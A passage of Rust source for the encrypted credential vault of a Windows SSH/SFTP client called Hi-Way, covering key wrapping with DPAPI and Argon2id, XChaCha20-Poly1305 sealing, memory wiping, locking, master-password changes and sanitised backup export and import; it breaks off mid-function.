//! The vault: everything Hi-Way remembers for the user — saved sessions with their passwords,
//! session folders, SFTP bookmarks, snippets, notes and quick-connect history — in one encrypted
//! file, %APPDATA%\Hi-Way\vault.dat. Nothing of it is ever written to disk in plain text. (Images
//! in notes are encrypted files of their own; their keys are in the vault. See notes.rs.)
//!
//! The contents (JSON) are sealed with XChaCha20-Poly1305 under a random 256-bit data key.
//! The data key is stored wrapped:
//!   * "windows"  mode: DPAPI(data key) — opens by itself for this Windows user on this PC.
//!   * "password" mode: DPAPI(XChaCha20-Poly1305 under Argon2id(master password)) — needs this
//!     Windows user *and* the master password; a copied file is useless without both.
//! Setting, changing or removing the master password also makes a new data key: older copies of
//! the file (backups, `vault-before-import-*.dat`) hold the previous one under the previous
//! protection, and must not open the vault as it is now.
//!
//! While unlocked, the decrypted contents and the data key stay in this process's memory only.
//! Saved passwords, the UI's lists and the key wipe themselves when they are dropped: when the
//! vault is locked (`vault_lock`), when the app exits, and whenever a newer version of the
//! contents takes the place of an older one.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::Mutex;

use argon2::{Algorithm, Argon2, Params, Version};
use base64::Engine;
use chacha20poly1305::aead::{Aead, KeyInit, Payload};
use chacha20poly1305::{XChaCha20Poly1305, XNonce};
use rand::Rng;
use serde::{Deserialize, Serialize};
use zeroize::{Zeroize, Zeroizing};

use crate::forward::ForwardSpec;
use crate::notes;
use crate::store::{Folder, StoredSession};

pub const B64: base64::engine::GeneralPurpose = base64::engine::general_purpose::STANDARD;
const FORMAT: &str = "hi-way-vault";
const VERSION: u32 = 1;
const AAD_DATA: &[u8] = b"hi-way-vault/1/data";
const AAD_KEY: &[u8] = b"hi-way-vault/1/key";
pub const KEY_LEN: usize = 32;
pub const NONCE_LEN: usize = 24;
const SALT_LEN: usize = 16;

/// Argon2id cost for new / changed master passwords (stored in the file, so it can be raised later).
/// 64 MiB, 3 passes: roughly half a second on a typical PC.
const KDF_M_KIB: u32 = 64 * 1024;
const KDF_T: u32 = 3;
const KDF_P: u32 = 1;
/// Upper bounds for KDF settings read from a vault file. They are not authenticated before
/// use, so an edited file could otherwise demand e.g. 4 TiB / a billion passes on unlock.
const KDF_M_KIB_MAX: u32 = 1024 * 1024;
const KDF_T_MAX: u32 = 64;
const KDF_P_MAX: u32 = 16;

const WRONG_PASSWORD: &str = "Wrong master password";

const CONFLICT: &str = "Another Hi-Way window has changed the vault since this window opened it, so this change was \
     not saved (saving would undo the other window's changes). Close this window and start Hi-Way again.";

/// Lists the UI may keep in the vault (everything else is rejected).
const ITEM_KINDS: &[&str] = &["bookmarks", "snippets", "quickHistory", notes::NOTES];

#[derive(Serialize, Deserialize, Clone, Copy, PartialEq, Eq, Debug)]
#[serde(rename_all = "lowercase")]
pub enum Mode {
    Windows,
    Password,
}

#[derive(Serialize, Deserialize, Clone, Debug)]
struct Kdf {
    alg: String,
    m: u32,
    t: u32,
    p: u32,
    salt: String,
}

/// What is on disk. Only `mode` and the KDF parameters are readable without the key.
#[derive(Serialize, Deserialize)]
struct Envelope {
    format: String,
    version: u32,
    mode: Mode,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    kdf: Option<Kdf>,
    /// the wrapped data key (see the module docs), base64
    key: String,
    /// The data key was made together with the present protection, so no older copy of the file
    /// holds it. Missing in vaults from before Hi-Way did that; see `vault_unlock`.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    fresh_key: bool,
    nonce: String,
    data: String,
}

/// The lists the UI keeps (`ITEM_KINDS`), by kind, and the keys of the images in notes
/// (`notes::KEYS`). People keep passwords in snippets and notes too, so their text is wiped like
/// saved passwords are.
#[derive(Serialize, Deserialize, Clone, Default)]
#[serde(transparent)]
pub struct Items(BTreeMap<String, serde_json::Value>);

impl Items {
    /// Sets a list; the one it replaces is wiped.
    pub fn put(&mut self, kind: String, list: serde_json::Value) {
        if let Some(mut old) = self.0.insert(kind, list) {
            wipe(&mut old);
        }
    }
}

impl std::ops::Deref for Items {
    type Target = BTreeMap<String, serde_json::Value>;
    fn deref(&self) -> &Self::Target {
        &self.0
    }
}

impl std::ops::DerefMut for Items {
    fn deref_mut(&mut self) -> &mut Self::Target {
        &mut self.0
    }
}

impl Drop for Items {
    fn drop(&mut self) {
        self.0.values_mut().for_each(wipe);
    }
}

fn wipe(v: &mut serde_json::Value) {
    match v {
        serde_json::Value::String(s) => s.zeroize(),
        serde_json::Value::Array(a) => a.iter_mut().for_each(wipe),
        serde_json::Value::Object(o) => o.values_mut().for_each(wipe),
        _ => {}
    }
}

/// The decrypted contents.
#[derive(Serialize, Deserialize, Clone, Default)]
pub struct VaultData {
    #[serde(default)]
    pub folders: Vec<Folder>,
    #[serde(default)]
    pub sessions: Vec<StoredSession>,
    #[serde(default)]
    pub items: Items,
}

struct Open {
    mode: Mode,
    kdf: Option<Kdf>,
    wrapped_key: String,
    key: Zeroizing<[u8; KEY_LEN]>,
    fresh_key: bool,
    data: VaultData,
    /// `nonce` of the file as this process last read or wrote it (None: no file yet). Every
    /// write uses a fresh random nonce, so another value on disk means another Hi-Way process
    /// wrote the vault meanwhile.
    disk_nonce: Option<String>,
}

static VAULT: Mutex<Option<Open>> = Mutex::new(None);

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct VaultStatus {
    /// "new" (no vault yet) | "locked" (needs the master password) | "unlocked"
    state: &'static str,
    mode: Option<Mode>,
}

// ───────────────────────── files ─────────────────────────

fn vault_path() -> Result<PathBuf, String> {
    Ok(crate::store::app_dir()?.join("vault.dat"))
}

fn read_envelope() -> Result<Option<Envelope>, String> {
    read_envelope_at(&vault_path()?)
}

fn read_envelope_at(path: &Path) -> Result<Option<Envelope>, String> {
    let text = match std::fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(format!("cannot read {}: {e}", path.display())),
    };
    let env: Envelope = serde_json::from_str(&text).map_err(|e| format!("{} is damaged: {e}", path.display()))?;
    if env.format != FORMAT || env.version != VERSION {
        return Err(format!("{} is not a vault this version of Hi-Way can open", path.display()));
    }
    Ok(Some(env))
}

/// Writes the vault; returns the new on-disk nonce for `Open::disk_nonce`.
fn write_vault(o: &Open, data: &VaultData) -> Result<String, String> {
    write_vault_at(&vault_path()?, o, data)
}

/// The contents as JSON, in a buffer that is wiped when dropped. Its size is worked out first:
/// a buffer that grows leaves its shorter self behind in memory, with the passwords so far.
fn to_json(data: &VaultData) -> Result<Zeroizing<Vec<u8>>, String> {
    struct Count(usize);
    impl std::io::Write for Count {
        fn write(&mut self, b: &[u8]) -> std::io::Result<usize> {
            self.0 += b.len();
            Ok(b.len())
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }
    let mut size = Count(0);
    serde_json::to_writer(&mut size, data).map_err(|e| e.to_string())?;
    let mut out = Zeroizing::new(Vec::with_capacity(size.0));
    serde_json::to_writer(&mut *out, data).map_err(|e| e.to_string())?;
    Ok(out)
}

fn write_vault_at(path: &Path, o: &Open, data: &VaultData) -> Result<String, String> {
    // Each Hi-Way process holds its own copy. Writing over a vault another process wrote since
    // we read it would silently undo its changes — e.g. revert a master password it just set,
    // leaving the vault protected by the Windows account only. Refuse instead.
    let on_disk = read_envelope_at(path).ok().flatten().map(|e| e.nonce);
    if on_disk != o.disk_nonce {
        return Err(CONFLICT.into());
    }
    let plain = to_json(data)?;
    let (nonce, sealed) = seal(&o.key, &plain, AAD_DATA)?;
    let nonce = B64.encode(nonce);
    let env = Envelope {
        format: FORMAT.into(),
        version: VERSION,
        mode: o.mode,
        kdf: o.kdf.clone(),
        key: o.wrapped_key.clone(),
        fresh_key: o.fresh_key,
        nonce: nonce.clone(),
        data: B64.encode(sealed),
    };
    let tmp = path.with_extension("dat.tmp");
    let text = serde_json::to_string_pretty(&env).map_err(|e| e.to_string())?;
    // flushed to disk before the rename: otherwise a power cut right after it can leave an
    // empty vault.dat behind — every saved session and password gone
    let write = || -> std::io::Result<()> {
        use std::io::Write;
        let mut f = std::fs::File::create(&tmp)?;
        f.write_all(text.as_bytes())?;
        f.sync_all()
    };
    write().map_err(|e| format!("cannot write {}: {e}", tmp.display()))?;
    std::fs::rename(&tmp, path).map_err(|e| format!("cannot replace {}: {e}", path.display()))?;
    Ok(nonce)
}

// ───────────────────────── crypto ─────────────────────────

pub fn random<const N: usize>() -> [u8; N] {
    let mut b = [0u8; N];
    rand::rng().fill_bytes(&mut b);
    b
}

fn cipher(key: &[u8; KEY_LEN]) -> XChaCha20Poly1305 {
    XChaCha20Poly1305::new_from_slice(key).expect("32-byte key")
}

pub fn seal(key: &[u8; KEY_LEN], msg: &[u8], aad: &[u8]) -> Result<([u8; NONCE_LEN], Vec<u8>), String> {
    let nonce = random::<NONCE_LEN>();
    let out = cipher(key)
        .encrypt(&XNonce::from(nonce), Payload { msg, aad })
        .map_err(|_| "encryption failed".to_string())?;
    Ok((nonce, out))
}

pub fn open_sealed(key: &[u8; KEY_LEN], nonce: &[u8], sealed: &[u8], aad: &[u8]) -> Option<Zeroizing<Vec<u8>>> {
    let nonce: [u8; NONCE_LEN] = nonce.try_into().ok()?;
    cipher(key)
        .decrypt(&XNonce::from(nonce), Payload { msg: sealed, aad })
        .ok()
        .map(Zeroizing::new)
}

fn derive(password: &str, kdf: &Kdf) -> Result<Zeroizing<[u8; KEY_LEN]>, String> {
    if kdf.alg != "argon2id" {
        return Err(format!("unsupported key derivation '{}'", kdf.alg));
    }
    if kdf.m > KDF_M_KIB_MAX || kdf.t > KDF_T_MAX || kdf.p > KDF_P_MAX {
        return Err("damaged vault: implausible key derivation settings".into());
    }
    let salt = B64.decode(&kdf.salt).map_err(|e| e.to_string())?;
    let params = Params::new(kdf.m, kdf.t, kdf.p, Some(KEY_LEN)).map_err(|e| e.to_string())?;
    let mut out = Zeroizing::new([0u8; KEY_LEN]);
    Argon2::new(Algorithm::Argon2id, Version::V0x13, params)
        .hash_password_into(password.as_bytes(), &salt, out.as_mut())
        .map_err(|e| e.to_string())?;
    Ok(out)
}

fn new_kdf() -> Kdf {
    Kdf { alg: "argon2id".into(), m: KDF_M_KIB, t: KDF_T, p: KDF_P, salt: B64.encode(random::<SALT_LEN>()) }
}

/// Wraps the data key for storage. `password` = None → Windows-account mode.
fn wrap_key(key: &[u8; KEY_LEN], password: Option<&str>) -> Result<(Mode, Option<Kdf>, String), String> {
    match password {
        None => Ok((Mode::Windows, None, B64.encode(dpapi::protect(key)?))),
        Some(pw) => {
            let kdf = new_kdf();
            let kek = derive(pw, &kdf)?;
            let (nonce, sealed) = seal(&kek, key, AAD_KEY)?;
            let inner = Zeroizing::new([nonce.as_slice(), &sealed].concat());
            Ok((Mode::Password, Some(kdf), B64.encode(dpapi::protect(&inner)?)))
        }
    }
}

/// Recovers the data key. Err(WRONG_PASSWORD) is the only error a user can fix by retrying.
fn unwrap_key(mode: Mode, kdf: Option<&Kdf>, wrapped: &str, password: Option<&str>) -> Result<Zeroizing<[u8; KEY_LEN]>, String> {
    let outer = B64.decode(wrapped).map_err(|e| format!("damaged vault key: {e}"))?;
    let inner = Zeroizing::new(dpapi::unprotect(&outer)?);
    let key_bytes: Zeroizing<Vec<u8>> = match mode {
        Mode::Windows => inner,
        Mode::Password => {
            let kdf = kdf.ok_or("damaged vault: key derivation settings missing")?;
            let pw = password.ok_or("the master password is required")?;
            if inner.len() <= NONCE_LEN {
                return Err("damaged vault key".into());
            }
            let kek = derive(pw, kdf)?;
            open_sealed(&kek, &inner[..NONCE_LEN], &inner[NONCE_LEN..], AAD_KEY).ok_or(WRONG_PASSWORD)?
        }
    };
    let key: [u8; KEY_LEN] = key_bytes.as_slice().try_into().map_err(|_| "damaged vault key".to_string())?;
    Ok(Zeroizing::new(key))
}

/// Err(WRONG_PASSWORD) unless `password` is the master password in use: for what takes more than
/// access to an unlocked window.
fn prove_password(kdf: Option<&Kdf>, wrapped: &str, key: &[u8; KEY_LEN], password: &str) -> Result<(), String> {
    let found = unwrap_key(Mode::Password, kdf, wrapped, Some(password))?;
    if *found == *key { Ok(()) } else { Err(WRONG_PASSWORD.into()) }
}

fn decrypt_data(key: &[u8; KEY_LEN], env: &Envelope) -> Result<VaultData, String> {
    let nonce = B64.decode(&env.nonce).map_err(|e| e.to_string())?;
    let sealed = B64.decode(&env.data).map_err(|e| e.to_string())?;
    let plain = open_sealed(key, &nonce, &sealed, AAD_DATA).ok_or("the vault is damaged (contents fail the integrity check)")?;
    serde_json::from_slice(&plain).map_err(|e| format!("the vault contents are damaged: {e}"))
}

fn open_envelope(env: Envelope, password: Option<&str>) -> Result<Open, String> {
    let key = unwrap_key(env.mode, env.kdf.as_ref(), &env.key, password)?;
    let data = decrypt_data(&key, &env)?;
    Ok(Open { mode: env.mode, kdf: env.kdf, wrapped_key: env.key, key, fresh_key: env.fresh_key, data, disk_nonce: Some(env.nonce) })
}

/// A new data key, wrapped, but not in use yet.
struct NewKey {
    mode: Mode,
    kdf: Option<Kdf>,
    wrapped_key: String,
    key: Zeroizing<[u8; KEY_LEN]>,
}

impl NewKey {
    /// `password` = None → Windows-account mode.
    fn make(password: Option<&str>) -> Result<NewKey, String> {
        let key = Zeroizing::new(random::<KEY_LEN>());
        let (mode, kdf, wrapped_key) = wrap_key(&key, password)?;
        Ok(NewKey { mode, kdf, wrapped_key, key })
    }
}

/// Seals the vault under a new data key and writes it. If that fails, `o` stays as it was.
fn adopt_key_at(path: &Path, o: &mut Open, new: NewKey) -> Result<(), String> {
    use std::mem::replace;
    // without a master password nothing could open a locked note: the locks go with it
    let unlocked = (new.mode == Mode::Windows).then(|| {
        let mut data = o.data.clone();
        notes::remove_locks(&mut data);
        data
    });
    let old = NewKey {
        mode: replace(&mut o.mode, new.mode),
        kdf: replace(&mut o.kdf, new.kdf),
        wrapped_key: replace(&mut o.wrapped_key, new.wrapped_key),
        key: replace(&mut o.key, new.key),
    };
    let old_fresh = replace(&mut o.fresh_key, true);
    match write_vault_at(path, o, unlocked.as_ref().unwrap_or(&o.data)) {
        Ok(nonce) => {
            o.disk_nonce = Some(nonce);
            if let Some(data) = unlocked {
                o.data = data;
            }
            Ok(())
        }
        Err(e) => {
            (o.mode, o.kdf, o.wrapped_key, o.key) = (old.mode, old.kdf, old.wrapped_key, old.key);
            o.fresh_key = old_fresh;
            Err(e)
        }
    }
}

/// Runs slow work (Argon2, DPAPI, large files) off the async runtime threads.
pub async fn blocking<T: Send + 'static>(f: impl FnOnce() -> Result<T, String> + Send + 'static) -> Result<T, String> {
    tauri::async_runtime::spawn_blocking(f).await.map_err(|e| e.to_string())?
}

// ───────────────────────── access for other modules ─────────────────────────

const LOCKED: &str = "The vault is locked";

pub fn read<R>(f: impl FnOnce(&VaultData) -> R) -> Result<R, String> {
    let g = VAULT.lock().unwrap();
    let o = g.as_ref().ok_or(LOCKED)?;
    Ok(f(&o.data))
}

/// Fails unless `password` is the master password. Where there is none, nothing is asked for.
pub async fn check_master_password(password: Zeroizing<String>) -> Result<(), String> {
    let (mode, kdf, wrapped, key) = {
        let g = VAULT.lock().unwrap();
        let o = g.as_ref().ok_or(LOCKED)?;
        (o.mode, o.kdf.clone(), o.wrapped_key.clone(), o.key.clone())
    };
    blocking(move || match mode {
        Mode::Windows => Ok(()),
        Mode::Password => prove_password(kdf.as_ref(), &wrapped, &key, &password),
    })
    .await
}

/// Seals something that is kept in a file of its own, under the vault's data key: readable only
/// while the vault is open, and only until the next change of the master password.
pub fn seal_beside(msg: &[u8], aad: &[u8]) -> Result<Vec<u8>, String> {
    let g = VAULT.lock().unwrap();
    let (nonce, sealed) = seal(&g.as_ref().ok_or(LOCKED)?.key, msg, aad)?;
    Ok([nonce.as_slice(), &sealed].concat())
}

/// Opens what `seal_beside` made, or None: the vault is locked or has another data key now.
pub fn open_beside(sealed: &[u8], aad: &[u8]) -> Option<Zeroizing<Vec<u8>>> {
    let g = VAULT.lock().unwrap();
    let (nonce, rest) = sealed.split_at_checked(NONCE_LEN)?;
    open_sealed(&g.as_ref()?.key, nonce, rest, aad)
}

/// Applies a change and writes the vault; memory is only updated once the file is written.
pub fn update<R>(f: impl FnOnce(&mut VaultData) -> Result<R, String>) -> Result<R, String> {
    let mut g = VAULT.lock().unwrap();
    let o = g.as_mut().ok_or(LOCKED)?;
    let mut next = o.data.clone();
    let r = f(&mut next)?;
    let nonce = write_vault(o, &next)?;
    o.data = next;
    o.disk_nonce = Some(nonce);
    Ok(r)
}

// ───────────────────────── commands ─────────────────────────

/// Current state. A Windows-account vault is opened on the spot. The page asks this once, when it
/// starts: a locked note that an earlier page had open is not open in this one.
#[tauri::command]
pub async fn vault_status() -> Result<VaultStatus, String> {
    notes::lock_all();
    if let Some(o) = VAULT.lock().unwrap().as_ref() {
        return Ok(VaultStatus { state: "unlocked", mode: Some(o.mode) });
    }
    let Some(env) = read_envelope()? else {
        return Ok(VaultStatus { state: "new", mode: None });
    };
    if env.mode == Mode::Password {
        return Ok(VaultStatus { state: "locked", mode: Some(Mode::Password) });
    }
    let opened = blocking(move || open_envelope(env, None)).await?;
    let mut g = VAULT.lock().unwrap();
    let mode = opened.mode;
    g.get_or_insert(opened);
    Ok(VaultStatus { state: "unlocked", mode: Some(mode) })
}

/// Creates an empty vault. `password` = None → protected by the Windows account only.
#[tauri::command]
pub async fn vault_create(password: Option<String>) -> Result<VaultStatus, String> {
    let password = password.map(Zeroizing::new);
    if password.as_deref().is_some_and(|p| p.is_empty()) {
        return Err("The master password cannot be empty".into());
    }
    if VAULT.lock().unwrap().is_some() || read_envelope()?.is_some() {
        return Err("A vault already exists".into());
    }
    let opened = blocking(move || {
        let NewKey { mode, kdf, wrapped_key, key } = NewKey::make(password.as_deref().map(|s| s.as_str()))?;
        let mut o = Open { mode, kdf, wrapped_key, key, fresh_key: true, data: VaultData::default(), disk_nonce: None };
        o.disk_nonce = Some(write_vault(&o, &o.data)?);
        Ok(o)
    })
    .await?;
    let mode = opened.mode;
    *VAULT.lock().unwrap() = Some(opened);
    Ok(VaultStatus { state: "unlocked", mode: Some(mode) })
}

#[tauri::command]
pub async fn vault_unlock(password: String) -> Result<VaultStatus, String> {
    let password = Zeroizing::new(password);
    if let Some(o) = VAULT.lock().unwrap().as_ref() {
        return Ok(VaultStatus { state: "unlocked", mode: Some(o.mode) });
    }
    let env = read_envelope()?.ok_or("There is no vault to unlock")?;
    let (mut opened, new_key) = blocking(move || {
        let o = open_envelope(env, Some(password.as_str()))?;
        let new_key = key_to_renew(&o, password.as_str())?;
        Ok((o, new_key))
    })
    .await?;
    let mut g = VAULT.lock().unwrap();
    if let Some(o) = g.as_ref() {
        return Ok(VaultStatus { state: "unlocked", mode: Some(o.mode) });
    }
    if let Some(new) = new_key {
        // not worth failing the unlock for (disk full, …): it is tried again at the next one
        let _ = adopt_key_at(&vault_path()?, &mut opened, new);
    }
    let mode = opened.mode;
    *g = Some(opened);
    Ok(VaultStatus { state: "unlocked", mode: Some(mode) })
}

/// Closes the vault until the master password is entered again: everything decrypted from it
/// is wiped from memory. Connections that are open stay open.
#[tauri::command]
pub async fn vault_lock() -> Result<VaultStatus, String> {
    let on_disk = read_envelope()?.map(|e| e.mode);
    let r = lock(&mut VAULT.lock().unwrap(), on_disk)?;
    crate::export::forget_all();
    Ok(r)
}

/// `on_disk`: how the vault file is protected at this moment (None: there is no file).
fn lock(open: &mut Option<Open>, on_disk: Option<Mode>) -> Result<VaultStatus, String> {
    match on_disk {
        Some(Mode::Password) => {}
        Some(Mode::Windows) => {
            return Err("There is no master password, so the vault would open again by itself. Set one in Settings first".into());
        }
        None => return Err("The vault file is gone, so this window holds the only copy of what was in it".into()),
    }
    *open = None;
    Ok(VaultStatus { state: "locked", mode: on_disk })
}

/// Wipes what is in memory; the app is about to exit.
pub fn close() {
    if let Ok(mut g) = VAULT.lock() {
        *g = None;
    }
    crate::export::forget_all();
}

/// Vaults whose master password was set by an earlier Hi-Way still use the data key from before
/// it, which any older copy of the file gives away. They get a new one at the next unlock.
fn key_to_renew(o: &Open, password: &str) -> Result<Option<NewKey>, String> {
    if o.fresh_key || o.mode != Mode::Password {
        return Ok(None);
    }
    NewKey::make(Some(password)).map(Some)
}

/// Sets, changes (`new` = Some) or removes (`new` = None) the master password.
/// `current` must be the present master password when there is one. Always makes a new data key.
/// Removing it also removes the locks of notes, which open with it.
#[tauri::command]
pub async fn vault_set_password(current: Option<String>, new: Option<String>) -> Result<VaultStatus, String> {
    let current = current.map(Zeroizing::new);
    let new = new.map(Zeroizing::new);
    if new.as_deref().is_some_and(|p| p.is_empty()) {
        return Err("The master password cannot be empty".into());
    }
    let (mode, kdf, wrapped, key) = {
        let g = VAULT.lock().unwrap();
        let o = g.as_ref().ok_or(LOCKED)?;
        (o.mode, o.kdf.clone(), o.wrapped_key.clone(), o.key.clone())
    };
    let new_key = blocking(move || {
        if mode == Mode::Password {
            // prove knowledge of the current password, not just access to an unlocked window
            let pw = current.as_deref().map(|s| s.as_str()).ok_or("Enter the current master password")?;
            prove_password(kdf.as_ref(), &wrapped, &key, pw)
                .map_err(|e| if e == WRONG_PASSWORD { "The current master password is wrong".to_string() } else { e })?;
        }
        NewKey::make(new.as_deref().map(|s| s.as_str()))
    })
    .await?;
    let mut g = VAULT.lock().unwrap();
    let o = g.as_mut().ok_or(LOCKED)?;
    adopt_key_at(&vault_path()?, o, new_key)?;
    Ok(VaultStatus { state: "unlocked", mode: Some(o.mode) })
}

/// Names of vault copies Hi-Way put aside earlier (before a replacing import, or on starting
/// over). They keep the protection they had, whatever happens to the master password now.
#[tauri::command]
pub async fn vault_older_copies() -> Result<Vec<String>, String> {
    let dir = crate::store::app_dir()?;
    let Ok(entries) = std::fs::read_dir(&dir) else { return Ok(vec![]) };
    let mut names: Vec<String> =
        entries.flatten().filter_map(|e| e.file_name().into_string().ok()).filter(|n| is_aside_name(n)).collect();
    names.sort();
    Ok(names)
}

/// A file name made by `aside_path`.
fn is_aside_name(n: &str) -> bool {
    [ASIDE_IMPORT, ASIDE_RESET].iter().any(|p| n.strip_prefix(p).is_some_and(|r| r.starts_with('-') && r.ends_with(".dat")))
}

/// Gives up on a vault that cannot be opened (forgotten master password, other Windows user,
/// damaged file): it is renamed aside — not deleted — and Hi-Way starts with a new, empty one.
#[tauri::command]
pub async fn vault_reset() -> Result<VaultStatus, String> {
    if VAULT.lock().unwrap().is_some() {
        return Err("The vault is open; there is nothing to reset".into());
    }
    let path = vault_path()?;
    if path.exists() {
        let aside = aside_path(ASIDE_RESET)?;
        std::fs::rename(&path, &aside).map_err(|e| format!("cannot move {} aside: {e}", path.display()))?;
    }
    Ok(VaultStatus { state: "new", mode: None })
}

#[tauri::command]
pub async fn vault_get_items(kind: String) -> Result<serde_json::Value, String> {
    check_kind(&kind)?;
    read(|d| match d.items.get(&kind) {
        Some(list) if kind == notes::NOTES => notes::for_ui(list),
        Some(list) => list.clone(),
        None => serde_json::Value::Array(vec![]),
    })
}

#[tauri::command]
pub async fn vault_set_items(kind: String, mut items: serde_json::Value) -> Result<(), String> {
    check_kind(&kind)?;
    if !items.is_array() {
        return Err("expected a list".into());
    }
    let gone = update(|d| {
        let is_notes = kind == notes::NOTES;
        if is_notes {
            notes::keep_locked(d, &mut items);
        }
        d.items.put(kind, items);
        if is_notes { notes::sweep(d) } else { Ok(vec![]) }
    })?;
    notes::remove_files(&gone);
    Ok(())
}

fn check_kind(kind: &str) -> Result<(), String> {
    if ITEM_KINDS.contains(&kind) { Ok(()) } else { Err(format!("unknown vault list '{kind}'")) }
}

// ───────────────────────── export ─────────────────────────

const AAD_EXPORT: &[u8] = b"hi-way-export/1/vault";
const EXPORT_CIPHER: &str = "xchacha20poly1305";
/// Same rule as the UI (components/VaultGate.tsx MIN_PASSWORD), counted the way JavaScript
/// counts string length (UTF-16 units), so both sides accept exactly the same passwords.
const MIN_EXPORT_PASSWORD: usize = 8;

/// The vault's contents for a backup file: sealed under a key derived from an export password
/// chosen for that file, so it opens on any PC — unlike vault.dat, whose key is bound to this
/// Windows account. Saved passwords inside are never written out in plain text.
#[derive(Serialize, Deserialize, Clone)]
pub struct SealedExport {
    encryption: String,
    kdf: Kdf,
    nonce: String,
    data: String,
}

/// How many of each thing a vault (or a part of one) holds.
#[derive(Serialize, Default, Clone, Debug, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct Counts {
    sessions: usize,
    folders: usize,
    bookmarks: usize,
    snippets: usize,
    notes: usize,
    quick_history: usize,
}

impl Counts {
    fn of(d: &VaultData) -> Counts {
        let mut c = Counts { sessions: d.sessions.len(), folders: d.folders.len(), ..Default::default() };
        for (kind, list) in d.items.iter() {
            c.add_item(kind, list.as_array().map_or(0, |a| a.len()));
        }
        c
    }

    fn add_item(&mut self, kind: &str, n: usize) {
        match kind {
            "bookmarks" => self.bookmarks += n,
            "snippets" => self.snippets += n,
            notes::NOTES => self.notes += n,
            "quickHistory" => self.quick_history += n,
            _ => {}
        }
    }
}

/// What the sealed part holds, readable without the password (counts only, no names).
#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ExportSummary {
    #[serde(flatten)]
    counts: Counts,
    saved_passwords: usize,
}

/// Seals a copy of the open vault under `export_password`. With a master password set,
/// `current` must be it: an unlocked window alone is not enough to carry the secrets away.
/// The images in notes come along as they are (see `notes::export_files`).
pub async fn seal_for_export(
    export_password: Zeroizing<String>,
    current: Option<Zeroizing<String>>,
) -> Result<(SealedExport, ExportSummary, serde_json::Map<String, serde_json::Value>), String> {
    if export_password.encode_utf16().count() < MIN_EXPORT_PASSWORD {
        return Err(format!("The export password needs at least {MIN_EXPORT_PASSWORD} characters"));
    }
    let (mode, kdf, wrapped, key, data) = {
        let g = VAULT.lock().unwrap();
        let o = g.as_ref().ok_or(LOCKED)?;
        (o.mode, o.kdf.clone(), o.wrapped_key.clone(), o.key.clone(), o.data.clone())
    };
    blocking(move || {
        if mode == Mode::Password {
            let pw = current.as_deref().map(|s| s.as_str()).filter(|s| !s.is_empty()).ok_or("Enter your master password")?;
            prove_password(kdf.as_ref(), &wrapped, &key, pw)
                .map_err(|e| if e == WRONG_PASSWORD { "The master password is wrong".to_string() } else { e })?;
        }
        let summary = ExportSummary { counts: Counts::of(&data), saved_passwords: data.sessions.iter().filter(|s| s.has_secret()).count() };
        let exp_kdf = new_kdf();
        let exp_key = derive(&export_password, &exp_kdf)?;
        let plain = to_json(&data)?;
        let (nonce, sealed) = seal(&exp_key, &plain, AAD_EXPORT)?;
        let sealed = SealedExport { encryption: EXPORT_CIPHER.into(), kdf: exp_kdf, nonce: B64.encode(nonce), data: B64.encode(sealed) };
        Ok((sealed, summary, notes::export_files(&data)?))
    })
    .await
}

// ───────────────────────── import ─────────────────────────

/// The UI keeps this many quick-connect entries (state/history.ts MAX); a merge adds no more.
const QUICK_HISTORY_MAX: usize = 15;

/// Opens the vault part of a backup file with its export password. The result is sanitized
/// (see `sanitize_incoming`): the file may come from anywhere.
pub async fn open_export(sealed: SealedExport, password: Zeroizing<String>) -> Result<VaultData, String> {
    if sealed.encryption != EXPORT_CIPHER {
        return Err(format!("unsupported encryption '{}' in the backup file", sealed.encryption));
    }
    blocking(move || {
        // derive() refuses implausible KDF settings: the file is not authenticated before this
        let key = derive(&password, &sealed.kdf)?;
        let nonce = B64.decode(&sealed.nonce).map_err(|_| "the backup file is damaged".to_string())?;
        let data = B64.decode(&sealed.data).map_err(|_| "the backup file is damaged".to_string())?;
        let plain = open_sealed(&key, &nonce, &data, AAD_EXPORT).ok_or("Wrong export password (or the file is damaged)")?;
        let mut d: VaultData = serde_json::from_slice(&plain).map_err(|e| format!("the backup's vault data is damaged: {e}"))?;
        sanitize_incoming(&mut d);
        Ok(d)
    })
    .await
}

/// Contents read from a backup file, made fit to hold: only the lists the UI keeps, entries of
/// the right shape, and every session / folder with a usable id that is unique in the file.
fn sanitize_incoming(d: &mut VaultData) {
    d.items.retain(|k, v| (ITEM_KINDS.contains(&k.as_str()) || k == notes::KEYS) && v.is_array());
    for (kind, list) in d.items.iter_mut() {
        let Some(arr) = list.as_array_mut() else { continue };
        if kind == "quickHistory" {
            arr.retain(|v| v.is_string());
            arr.truncate(QUICK_HISTORY_MAX);
        } else {
            arr.retain(|v| v.is_object());
        }
        if kind == notes::KEYS {
            arr.retain(notes::valid_key); // their ids become file names
        }
        if kind == "bookmarks" {
            // the UI turns whatever is here into text, so ["\\\\host\\share"] would become a path
            // that `preview_against` did not see as one
            for b in arr.iter_mut().filter_map(|v| v.as_object_mut()) {
                b.retain(|k, v| k != "local" || v.is_string());
            }
        }
        let mut seen = HashSet::new();
        arr.retain(|v| seen.insert(item_key(v)));
    }
    let mut seen = HashSet::new();
    d.folders.retain(|f| !f.id.trim().is_empty() && seen.insert(f.id.clone()));
    for s in d.sessions.iter_mut() {
        if s.id().trim().is_empty() {
            s.profile_mut().id = uuid::Uuid::new_v4().to_string();
        }
    }
    let mut seen = HashSet::new();
    d.sessions.retain(|s| seen.insert(s.id().to_string()));
}

/// Clears references that lead nowhere — a folder's parent, a session's folder or jump host —
/// and cuts folder loops (A inside B inside A), which would hide those folders and every
/// session in them from the sidebar.
fn repair_links(d: &mut VaultData) {
    let folder_ids: HashSet<String> = d.folders.iter().map(|f| f.id.clone()).collect();
    for f in d.folders.iter_mut() {
        if f.parent_id.as_ref().is_some_and(|p| *p == f.id || !folder_ids.contains(p)) {
            f.parent_id = None;
        }
    }
    let mut parent: HashMap<String, String> =
        d.folders.iter().filter_map(|f| f.parent_id.clone().map(|p| (f.id.clone(), p))).collect();
    let n = d.folders.len();
    for f in d.folders.iter_mut() {
        // walk up; arriving back at this folder means it is part of a loop: make it a top folder
